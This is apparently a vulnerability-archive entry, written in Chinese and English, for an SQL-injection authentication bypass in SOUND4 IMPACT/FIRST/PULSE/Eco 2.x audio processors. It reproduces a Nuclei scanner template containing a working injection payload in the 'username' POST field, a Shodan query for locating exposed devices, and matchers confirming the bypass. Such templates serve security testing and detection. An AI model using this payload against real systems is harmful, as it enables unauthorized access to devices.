---
title: 'sound4-impact-auth-bypass: SOUND4 IMPACT/FIRST/PULSE/Eco <= 2.x - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sound4 Impact
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/0HRd6Pgf4eg37NnKJCv1fBiBrSqiHKzloruOBhbhnPLvdR2mG13O_9crh16iVcD95hT3rdjDXZpJGif1otmRlVxBJ_P0o_uslQybYYC2LvXPJRFEIjN8hd4GMQNLsds-ommKV8kSLSu2L18
references:
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-hardcoded-credentials-authentication-bypass
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-auth-bypass.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-50696
- https://www.exploit-db.com/exploits/51171
- https://cve.imfht.com/detail/CVE-2022-50696?lang=en
- https://www.zeroscience.mk/advisories/ZSL-2022-5723.html
- https://app.opencve.io/cve/?product=impact&vendor=sound4
- https://www.exploit-db.com/exploits/51169
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-sql-injection-via-authentication-bypass
- https://www.zeroscience.mk/advisories/ZSL-2022-5726.html
- https://cve.org/CVERecord?id=CVE-2022-50694
---

# sound4-impact-auth-bypass: SOUND4 IMPACT/FIRST/PULSE/Eco <= 2.x - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0HRd6Pgf4eg37NnKJCv1fBiBrSqiHKzloruOBhbhnPLvdR2mG13O_9crh16iVcD95hT3rdjDXZpJGif1otmRlVxBJ_P0o_uslQybYYC2LvXPJRFEIjN8hd4GMQNLsds-ommKV8kSLSu2L18) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sound4 Impact
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application suffers from an SQL Injection vulnerability. Input passed through the 'username' POST parameter in 'index.php' is not properly sanitised before being returned to the user or used in SQL queries. This can be exploited to manipulate SQL queries by injecting arbitrary SQL code and bypass the authentication mechanism.

## PoC

```yaml
id: sound4-impact-auth-bypass

info:
  name: SOUND4 IMPACT/FIRST/PULSE/Eco <= 2.x - Authentication Bypass
  author: r3Y3r53
  severity: high
  description: |
    The application suffers from an SQL Injection vulnerability. Input passed through the 'username' POST parameter in 'index.php' is not properly sanitised before being returned to the user or used in SQL queries. This can be exploited to manipulate SQL queries by injecting arbitrary SQL code and bypass the authentication mechanism.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5727.php
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-1548359600
  tags: sqli,zeroscience,sound4,auth-bypass,vuln

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=%27%2Bjoxvy--%2Bz&password=ffesdf

    redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Network Diagnostic:", "disconnect the user")'
        condition: and
# digest: 4b0a004830460221008c50ecd1b5d18c107083b776ad9b90609275e357cd3ffd1c20378d692516ebfe022100c292789352bf963ba2a8e410b2801a331463739cbaac64a520fc6c8b2932340b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sound4-impact-auth-bypass-sound4-impact-first-pulse-eco-2-x-authentication-bypass.yaml`](../../pocs/2025/2025_sound4-impact-auth-bypass-sound4-impact-first-pulse-eco-2-x-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-auth-bypass.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-hardcoded-credentials-authentication-bypass
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-auth-bypass.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-50696
- https://www.exploit-db.com/exploits/51171
- https://cve.imfht.com/detail/CVE-2022-50696?lang=en
- https://www.zeroscience.mk/advisories/ZSL-2022-5723.html
- https://app.opencve.io/cve/?product=impact&vendor=sound4
- https://www.exploit-db.com/exploits/51169
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-sql-injection-via-authentication-bypass
- https://www.zeroscience.mk/advisories/ZSL-2022-5726.html
- https://cve.org/CVERecord?id=CVE-2022-50694
